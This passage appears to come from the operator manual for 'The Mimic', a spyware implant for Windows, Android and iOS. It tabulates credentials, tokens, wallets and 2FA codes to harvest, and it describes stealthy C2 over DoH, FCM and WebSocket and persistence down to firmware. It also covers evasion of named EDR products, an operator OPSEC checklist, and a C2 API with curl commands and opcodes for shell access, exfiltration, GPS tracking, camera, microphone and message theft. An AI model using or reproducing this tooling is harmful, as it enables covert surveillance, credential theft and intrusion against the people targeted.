| SSH keys | File scan of ~/.ssh/ | File access |
| AWS/Azure/GCP tokens | Known config file paths | File access |
| WiFi passwords | `netsh wlan show profile key=clear` | Admin (optional) |
| Windows Credential Manager | `cmdkey /list` | User context |
| RDP files | Recursive scan | File access |
| .env files | Recursive scan, keyword filtered | File access |

### 12.3 Android Harvesting

| Source | Method | Requires |
|--------|--------|----------|
| Chrome/Edge passwords | SQLite in app-private dir | Root |
| Chrome/Edge cookies | SQLite, high-value domains | Root |
| Firefox passwords | logins.json in profile dir | Root |
| App tokens (GitHub, Slack, AWS) | shared_prefs XML + databases | Root |
| SSH keys | Scan Termux/JuiceSSH/ConnectBot dirs | Root |
| Cloud tokens (AWS, GCP, Azure, Kube) | Known config paths | Root or Termux |
| WiFi passwords | WifiConfigStore.xml | Root |
| Crypto wallets | App databases + shared_prefs | Root |
| Messaging tokens | WhatsApp, Telegram, Signal, Discord | Root |
| VPN configs | /data/misc/vpn/ + .ovpn files | Root |
| Password manager DBs | .kdbx, .1pif, .psafe3 file scan | Storage access |
| TOTP codes | Accessibility Service UI reading | A11y permission |
| 2FA SMS codes | Notification interception | A11y permission |

### 12.4 iOS Harvesting

| Source | Method | Requires |
|--------|--------|----------|
| Keychain (everything) | Direct database read via kernel R/W | Kernel access |
| iCloud tokens | Accounts database | Kernel access |
| Safari passwords | In Keychain | Kernel access |
| Safari cookies | Cookies.binarycookies file | Kernel access |
| WiFi passwords | In Keychain + known-networks plist | Kernel access |
| App tokens | App container scan | Kernel access |
| Crypto wallets | App containers + Keychain | Kernel access |

---

## 13. C2 Communication Channels

### 13.1 Channel Priority

| Priority | Channel | Latency | Stealth | Capacity | Platform |
|----------|---------|---------|---------|----------|----------|
| 1 | WebSocket | Low | High | High | All |
| 2 | FCM Push | Medium | Very High | Low | Android |
| 3 | DoH | Medium | Very High | Low | All |
| 4 | HTTPS | Medium | Medium | High | All |

The C2 controller automatically fails over through channels in priority order.

### 13.2 DoH (DNS-over-HTTPS)

- Beacons encoded in DNS subdomain labels
- Queries sent as `application/dns-message` POST to Cloudflare/Google/Quad9
- On the wire: HTTPS to 1.1.1.1 or 8.8.8.8
- Indistinguishable from normal DNS resolution
- Server responds with tasking in DNS A/TXT records

### 13.3 WebSocket

- Persistent bidirectional connection (`wss://`)
- Low-latency tasking and data transfer
- Used for large data exfiltration
- Connection established during high-activity periods (more traffic to blend with)

### 13.4 FCM (Android only)

- Firebase Cloud Messaging silent push
- Traffic goes through Google infrastructure
- Implant registers FCM token with C2
- C2 sends silent pushes to wake implant
- Survives process kill — GMS redelivers the message
- Indistinguishable from any app receiving push notifications

### 13.5 HTTPS

- Standard HTTPS POST with certificate pinning
- Chrome mobile user-agent
- Fallback when other channels fail
- Shaped to look like app update checks or telemetry

### 13.6 Beacon Shaping

All beacon intervals are shaped by the behavioral model:
- Active hours → shorter intervals (more traffic to hide in)
- Quiet hours → longer intervals (don't generate anomalous traffic)
- Default base: 300 seconds (5 minutes)
- Range: 150s (active) to 600s (quiet)

---

## 14. Behavioral Envelope

### 14.1 What Is Learned

During the LEARN phase (48 hours default), the implant observes:

| Metric | How | Used For |
|--------|-----|----------|
| Active hours | Keyboard/screen activity per hour | Only operate during normal hours |
| App usage | Foreground window/app sampling | Migrate into expected processes |
| Network baseline | Hourly connection counts | Shape C2 to match traffic profile |
| Typing rhythm | Inter-key intervals (timing only, not keystrokes) | Behavioral fingerprint |
| Idle patterns | Per-hour idle durations | Operate during normal idle windows |
| Location patterns | GPS/WiFi/cell per hour (mobile) | Only operate at expected locations |

### 14.2 How It Gates Operations

Every operation checks `model.is_within_envelope()` before executing:

1. **Is this a normal active hour?** If the user is typically idle at 3 AM, the implant is silent at 3 AM.
2. **Is network activity normal?** If baseline shows 50 connections/hour and we'd push it to 200, hold off.
3. **Is the location expected?** (Mobile) If the target is at a new location, reduce activity.

### 14.3 Why This Defeats EDR

Traditional EDR detects anomalies: unusual processes, unusual network traffic, unusual timing. The Mimic generates no anomalies because it operates within the learned baseline. From EDR's perspective, there is no signal to detect.

---

## 15. Persistence Mechanisms

### 15.1 Windows

| Mechanism | Privilege | Survives Reboot | In Dropper v2 |
|-----------|-----------|-----------------|---------------|
| Registry Run key | User | Yes | Yes |
| Scheduled Task | User/Admin | Yes | Yes |
| WMI Event Subscription | Admin | Yes | Yes |
| COM Hijack | User | Yes | Yes |
| ADS storage | User | Yes (data only) | No (Mimic core) |

### 15.2 Android

| Tier | Mechanism | Privilege | Survives |
|------|-----------|-----------|----------|
| 1 | BOOT_COMPLETED receiver | App | Reboot |
| 1 | FCM wake-up | App | Process kill + reboot |
| 1 | WorkManager periodic | App | Reboot |
| 1 | AlarmManager exact | App + SCHEDULE_EXACT_ALARM | Reboot |
| 2 | System library replacement | Root | Reboot + OTA update |
| 2 | Framework bytecode patch | Root | Reboot + library restore |
| 2 | Crash handler hijack | Root | Reboot |
| 2 | SELinux policy modification | Root | Until reboot |
| 2 | Watchdog daemon (60s check) | Root | Tampering |
| 3 | Baseband firmware | Root + baseband access | Factory reset |

### 15.3 iOS

| Tier | Mechanism | Requirement | Survives |
|------|-----------|-------------|----------|
| 1 | Re-exploitation (Aladdin/iMessage/watering hole) | C2 server | Reboot (re-infects) |
| 2 | LaunchDaemon | Jailbreak or PPL bypass (pre-A15) | Reboot |
| 3 | BCM4387 coprocessor firmware | Kernel R/W | iOS update, factory reset |

---

## 16. Evasion & Anti-Forensics

### 16.1 Windows Evasion

| Technique | Module | Detection Difficulty |
|-----------|--------|---------------------|
| NTFS ADS storage | Ghost Storage | Medium (ADS scan detects) |
| Process parasitism (APC/thread) | Parasite | High (no foreign process) |
| DoH C2 shaped to baseline | C2 Shaper | Very High (normal DNS) |
| Temporal gating (active hours only) | Orchestrator | Very High (no anomalous timing) |
| False prefetch files | Ghost Storage | High (wastes analyst time) |
| Decoy network connections | Ghost Storage | High (misdirection) |
| AMSI patch (memory) | Brain | Medium (known technique) |
| Indirect syscalls (ntdll gadget) | Syscalls v2 | High (clean return address) |
| ETW blinding (EtwEventWrite NOP) | Syscalls v2 | Medium-High |
| Patchless AMSI (hardware BP) | Syscalls v2 | High (no memory modification) |
| Sleep obfuscation (RC4 .text) | Syscalls v2 | High (encrypted during sleep) |
| Call stack spoofing | Syscalls v2 | High (clean stack frames) |
| BYOVD (wsftprm.sys) | Rootkit v2 | Medium (driver load event) |
| Module stomping | Rootkit v2 | High (backed memory region) |

### 16.2 Android Evasion

| Technique | Detection Difficulty |
|-----------|---------------------|
| Behavioral envelope (normal hours/apps) | Very High |
| FCM C2 (Google infrastructure traffic) | Very High |
| DoH C2 (standard DNS traffic) | Very High |
| Emulator detection | Medium |
| Debugger detection (TracerPid) | Medium |
| Forensic app detection | Medium |
| Polymorphic APK (per-target build) | High |
| Play Integrity bypass (Magisk/Shamiko) | Medium-High |

### 16.3 iOS Evasion

| Technique | Detection Difficulty |
|-----------|---------------------|
| JS-only implant (no native code) | Very High (bypasses code signing) |
| In-memory operation (no disk artifacts) | Very High |
| Lockdown Mode detection | High (abort if enabled) |
| iOS sandbox blocks EDR entirely | Very High (EDR can't see anything) |

### 16.4 Anti-Analysis Response (Windows)

When forensic tools are detected (Procmon, Wireshark, IDA, x64dbg, Sysmon, etc.):

1. **During LEARN phase:** Go dormant for 1 hour, then resume
2. **During ACTIVE phase:** Generate misdirection (false prefetch, decoy connections), reduce activity for 5 minutes

The implant does NOT exit — it misdirects. Exiting would itself be an indicator.

---

## 17. Self-Destruct

### 17.1 Triggering

```
mimic(session)> destruct
CONFIRM SELF-DESTRUCT (type 'yes'): yes
Self-destruct command queued.
```

Or via API:

```bash
curl -X POST https://your-server/api/v1/task \
  -H "Content-Type: application/json" \
  -d '{"session_id": "SESSION_ID", "opcode": 16}'
```

Opcode `0x10` = self-destruct on all platforms.

### 17.2 What Gets Removed

**Windows:**
- All NTFS ADS streams (keystroke store, exfil store, state vault)
- Registry artifacts
- PowerShell event logs

**Android:**
- All persistence layers (boot receiver, WorkManager, system libs, watchdog)
- Encrypted storage directory
- App data (`pm clear`)

**iOS:**
- BCM4387 SRAM zeroed (if firmware persistence was installed)
- LaunchDaemon removed (if installed)
- Re-exploitation configuration cleared from C2

---

## 18. OPSEC Checklist

### Before Deployment

- [ ] Change default C2 domain from `update-check.azurewebsites.net`
- [ ] Change ADS stream names from defaults (Windows)
- [ ] Change app package name from `com.devicecare.manager` if needed (Android)
- [ ] Change locker passphrase hash in FileLocker (Windows)
- [ ] Generate fresh TLS certificates
- [ ] Deploy C2 behind CDN (Cloudflare recommended)
- [ ] Set up FCM project for Android push C2
- [ ] Test implant in isolated environment first
- [ ] Verify C2 domain resolves and beacons arrive

### During Operation

- [ ] Monitor C2 dashboard for implant health
- [ ] Don't beacon during target's inactive hours (automatic, but verify)
- [ ] Don't exfiltrate large files during low-activity periods
- [ ] Rotate C2 domain if burned
- [ ] Keep exploit server separate from C2 server
- [ ] Use separate infrastructure for each target (ideally)

### Burn Procedures

- [ ] Self-destruct implant
- [ ] Verify loot database is secured
- [ ] Tear down C2 infrastructure
- [ ] Rotate all credentials that may have been exposed

---

## 19. Troubleshooting

### 19.1 Implant Not Beaconing

1. **Check C2 server is running:** `curl https://your-server:8443/api/v1/stats`
2. **Check DNS resolution:** Does the C2 domain resolve from the target?
3. **Check TLS:** Is the certificate valid? Try `--debug` mode.
4. **Check firewall:** Is outbound 443/8443 allowed from target?
5. **Check behavioral envelope:** Is it currently an "active hour" per the model?

### 19.2 Accessibility Service Not Working (Android)

1. **User must manually enable** in Settings → Accessibility
2. **Some OEMs restrict background services:** Check battery optimization settings
3. **Android 16 APM blocks Accessibility:** Only affects users who enabled Advanced Protection Mode (rare)
4. **App crashes after enable:** Check logcat for permission issues

### 19.3 No Credentials Found (Android)

1. **Root required** for Chrome/Firefox database access
2. **Check if app directories exist:** `ls /data/data/com.android.chrome/`
3. **Android Keystore encryption:** Some credentials can't be decrypted without the device's hardware-bound key

### 19.4 iOS Implant Not Loading

1. **Lockdown Mode blocks JIT:** Check if Lockdown Mode is enabled
2. **iOS version too new:** DarkSword chain patched in iOS 18.7.7 / 26.3
3. **MIE (iPhone 17):** Memory tagging makes heap corruption probabilistic — use logic bug chain instead
4. **Native Bridge not set up:** Exploit chain must establish `__mimic_native_call` before loading implant

### 19.5 GPS Not Working (Android)

1. **Location permission required:** Check if app has ACCESS_FINE_LOCATION
2. **Location services disabled:** Target may have GPS off
3. **Emulator:** GPS doesn't work reliably in Android emulators
4. **Battery saver mode:** May restrict background location access

### 19.6 Large Exfil Failing

1. **Check exfil queue size:** Queue has 50MB max by default
2. **Use WebSocket for large transfers** (auto-selected if connected)
3. **DoH is limited to ~30 bytes per DNS label** — not suitable for large data
4. **Check beacon interval:** Data flushes happen on beacon cycle

---

## 20. API Reference

### 20.1 C2 Server API

#### POST /api/v1/check — Beacon

Request:
```json
{
    "id": "session-uuid",
    "v": "A1.5.0",        // A=Android, M=iOS, W=Windows
    "src": "bridge_head",
    "ts": 1712400000,
    "data": "base64..."   // Optional inline data
}
```

Response (no tasking):
```json
{"status": "ok"}
```

Response (with tasking):
```json
{
    "status": "ok",
    "cmd": "base64_encoded_opcode_and_payload"
}
```

#### POST /api/v1/telemetry — Exfiltration

Request:
```json
{
    "id": "session-uuid",
    "type": "credentials",
    "ts": 1712400000,
    "payload": "base64_encoded_data"
}
```

#### POST /api/v1/task — Queue Task

Request:
```json
{
    "session_id": "session-uuid",
    "opcode": 2,
    "payload": "whoami"
}
```

#### GET /api/v1/location/{session_id} — GPS History

Query params: `limit=1000`, `since=1712400000`

Response:
```json
{
    "session_id": "...",
    "latest": {"latitude": 32.1, "longitude": -97.2, "timestamp": 1712400000},
    "history": [...],
    "count": 500
}
```

### 20.2 Opcodes

| Opcode | Hex | Function | Payload | Platform |
|--------|-----|----------|---------|----------|
| 1 | 0x01 | Heartbeat ACK | — | All |
| 2 | 0x02 | Shell command | Command string | All |
| 3 | 0x03 | Read file | File path | All |
| 4 | 0x04 | Write data | Path length (2B) + path + data | All |
| 5 | 0x05 | Config / Locker | Float=interval, other=passphrase | Windows |
| 6 | 0x06 | Force migrate | PID (4B LE) | Windows |
| 16 | 0x10 | Self-destruct | — | All |
| 32 | 0x20 | GPS query | — | Mobile |
| 33 | 0x21 | Start GPS tracking | Interval (seconds) | Mobile |
| 34 | 0x22 | Stop GPS tracking | — | Mobile |
| 35 | 0x23 | Location history | — | Mobile |
| 36 | 0x24 | Set geofence | JSON config | Mobile |
| 37 | 0x25 | Camera capture | "front" or "rear" | Mobile |
| 38 | 0x26 | Microphone record | Duration (seconds) | Mobile |
| 39 | 0x27 | Get contacts | — | Mobile |
| 40 | 0x28 | Get messages | Limit count | Mobile |
| 41 | 0x29 | Get call log | Limit count | Mobile |
| 42 | 0x2A | Get installed apps | — | Mobile |
| 43 | 0x2B | Screenshot | — | Mobile |
| 44 | 0x2C | Get clipboard | — | Mobile |
| 45 | 0x2D | Set clipboard | Replacement text | Mobile |
| 46 | 0x2E | Get WiFi networks | — | Mobile |
| 47 | 0x2F | Start NFC relay | — | Android |
| 48 | 0x30 | Trigger re-exploit | — | iOS |

---

## 21. 2026 EDR Evasion Reference

### 21.1 Windows EDR Evasion (Defeats CrowdStrike, SentinelOne, Defender ATP, Carbon Black, Tanium, Trellix, Cylance, Elastic)

| Technique | Module | What It Defeats | Detection Difficulty |
|-----------|--------|----------------|---------------------|
| Behavioral envelope (active hours only) | Profiler + Orchestrator | All behavioral anomaly detection | Very High |
| Process parasitism (APC + thread hijack) | Parasite | Process-based detection (no foreign process) | Very High |
| DoH C2 shaped to user traffic baseline | C2 Shaper | Network anomaly detection | Very High |
| NTFS ADS encrypted storage | Ghost Storage | File-based scanning | Medium |
| Indirect syscalls (JMP to ntdll gadget) | Syscalls v2 | InstrumentationCallback, syscall monitoring | High |
| ETW blinding (EtwEventWrite → ret) | Syscalls v2 | .NET/PowerShell/TI ETW providers | High |
| Patchless AMSI (hardware breakpoint DR0) | Syscalls v2 | AMSI scanning (no memory patch to detect) | Very High |
| Sleep obfuscation (RC4-encrypt .text) | Syscalls v2 | Memory scanning during idle | Very High |
| Call stack spoofing (kernel32 frames) | Syscalls v2 | Stack walking during API calls | High |
| BYOVD (wsftprm.sys, not blocklisted April 2026) | Rootkit v2 | EDR process protection | Medium |
| EDR process termination via driver IOCTL | Rootkit v2 | MsSense, csfalcon, SentinelAgent, cb, tanium, xagt, CylanceSvc, elastic-endpoint | High |
| DKOM kernel callback removal | Rootkit v2 | PspCreateProcessNotifyRoutine, thread/image callbacks | High |
| Module stomping (overwrite legit DLL .text) | Rootkit v2 | Memory region analysis (code appears "backed") | High |
| False prefetch + decoy connections | Ghost Storage | Manual forensic analysis | High |

### 21.2 Android EDR Evasion (Defeats Zimperium z9, Lookout, CrowdStrike Falcon Mobile, Defender for Mobile)

| Technique | Why It Works |
|-----------|-------------|
| Behavioral envelope | Only operates during learned active hours and expected locations |
| Accessibility Service | Legitimate Android system component — EDR can't distinguish malicious a11y from legitimate |
| FCM C2 | Traffic goes through Google's own infrastructure — indistinguishable from any app receiving push notifications |
| DoH beacons | DNS-over-HTTPS to 1.1.1.1/8.8.8.8 — looks like standard DNS resolution |
| Emulator detection | Detects Zimperium/Lookout sandbox environments and stays dormant |
| Debugger detection | Checks TracerPid, aborts if under analysis |
| 82% of detections are malware-free | EDR focuses on malware signatures; behavioral implants that don't install malware binaries evade this entirely |

### 21.3 iOS EDR Evasion (CrowdStrike, Zimperium, Lookout, iVerify are all fundamentally limited)

| Fact | Implication |
|------|-------------|
| iOS sandbox blocks EDR from seeing kernel memory, other processes, syscalls, or file contents | EDR on iOS is a phishing filter + device posture checker, not a real endpoint agent |
| JS-only implant (DarkSword architecture) | No native code = no code signing check to fail |
| In-memory operation (GHOSTBLADE variant) | Zero disk artifacts between reboots |
| BCM4387 firmware persistence | Below the IOMMU — iOS itself cannot see the persistence payload |
| iVerify uses log/crash pattern analysis | The Mimic doesn't produce the crash signatures that iVerify's ML models match |

## 22. File Reference

### 22.1 Totals

- **77 files**
- **3,306,041 bytes uncompressed (3.3 MB)**
- **~537 KB compressed (The_Mimic.zip)**
- **Languages:** Python (26), JavaScript (11), Java (6), Objective-C (1), C/C++ (12), Batch (3), XML (5), Gradle (3), HTML (2), Markdown (4), APK (1)

### 22.2 By Directory

| Directory | Files | Size | Content |
|-----------|-------|------|---------|
| windows/ | 12 | 250 KB | Python implant + lateral movement + dropper + paper |
| cpp/ | 12 | 148 KB | C++ native implant + rootkit v2 + indirect syscalls v2 |
| mobile_core/ | 6 | 150 KB | Shared behavioral envelope, C2, GPS, harvesting, brain |
| android/ | 19 | 173 KB | Python logic + Java APK source + compiled APK (33KB) |
| ios/ | 4 | 72 KB | JS implant + Obj-C bridge + persistence (BCM4387) |
| delivery/ | 17 | 2.4 MB | DarkSword chain (38K lines) + 4 exploit crafters + orchestrator |
| infrastructure/ | 3 | 49 KB | Unified C2 server + operator CLI |
| docs/ | 1 | 55 KB | User manual |
| root | 3 | 23 KB | README + build.bat + packager |

---

*The Mimic — 2026*
